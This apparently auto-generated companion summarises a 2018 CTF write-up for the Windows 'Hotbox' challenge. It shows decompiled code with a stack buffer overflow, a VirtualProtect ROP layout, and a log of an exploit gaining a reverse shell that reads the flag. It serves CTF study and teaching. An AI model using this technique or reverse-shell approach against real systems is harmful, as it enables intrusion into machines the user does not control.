# Hotbox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EB2407334221D638`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/blazectf-2018/hotbox-420/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/hotbox-420/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for Hotbox.

## Concept

Reproduce the documented solution for Hotbox and recover the flag.

## Objective

Reproduce the documented solution for Hotbox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, x64dbg

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
open the WINDOWS!!! you know how to reuse a sockfd right?

ncat hotbox.420blaze.in 42069 (expect 1 in 4 requests to fail, but 42070 and 42071 are available now also)

if you can't pwn, plz open your own windows: X13-04874.img - Version 5.2.3790

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
char recvbuf[2048]; // [esp+0h] [ebp-A54h]
struct WSAData WSAData; // [esp+800h] [ebp-254h]
char sendbuf[128]; // [esp+990h] [ebp-C4h]
struct sockaddr addr; // [esp+A10h] [ebp-44h]
struct sockaddr name; // [esp+A20h] [ebp-34h]
int v24; // [esp+A30h] [ebp-24h]
int addrlen; // [esp+A34h] [ebp-20h]
int v26; // [esp+A38h] [ebp-1Ch]
const char *v27; // [esp+A3Ch] [ebp-18h]
DWORD pRead; // [esp+A40h] [ebp-14h]
SOCKET s; // [esp+A44h] [ebp-10h]
SOCKET sock; // [esp+A48h] [ebp-Ch]
u_short port; // [esp+A4Ch] [ebp-8h]
int readlen; // [esp+A50h] [ebp-4h]
int savedregs; // [esp+A54h] [ebp+0h]
// ...
readlen = recv(sock, recvbuf, 2048, 0);
// ...
memcpy((unsigned int)sendbuf, (unsigned int)recvbuf, readlen);
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
+0x00 VirtualProtect (stdcall with ebp stack)
+0x04 return address of our shellcode from VirtualProtect
+0x08 0x12c000 (address of stack)
+0x0c 0x4000 (length to protect)
+0x10 0x40 (PAGE_EXECUTE_READWRITE)
+0x14 0x0041901E (lpflOldProtect, this is required to be some writeable address so I just pass it some crap in .data)

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python fuck.py

stage1 done
received connectback from ('{target_ip}', 52682)
stage2 done
Listening on [0.0.0.0] (family 0, port 4444)
Connection from c-67-171-55-160.hsd1.wa.comcast.net 52732 received!
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.

C:\Documents and Settings\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 20FE-D5C9

 Directory of C:\Documents and Settings\Administrator\Desktop

04/22/2018  05:06 AM              .
04/22/2018  05:06 AM              ..
04/20/2018  12:45 AM            95,744 blazectf-1.exe
04/22/2018  05:06 AM                 8 commandos_saw_ur_msg_esbr_lol
04/22/2018  03:14 AM                 5 esbr_was_here_now_stop_pwning_and_start_blazin
04/21/2018  01:02 PM             4,447 fixer.bat
04/20/2018  12:01 AM                54 flag.txt
04/20/2018  12:45 AM                41 run.bat
04/20/2018  12:45 AM                41 run2.bat
04/20/2018  12:45 AM                41 run3.bat
               8 File(s)        100,381 bytes
               2 Dir(s)  39,840,907,264 bytes free

C:\Documents and Settings\Administrator\Desktop>type flag.txt
type flag.txt
<REDACTED_FLAG>
C:\Documents and Settings\Administrator\Desktop>
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/blazectf-2018/hotbox-420/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/hotbox-420/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
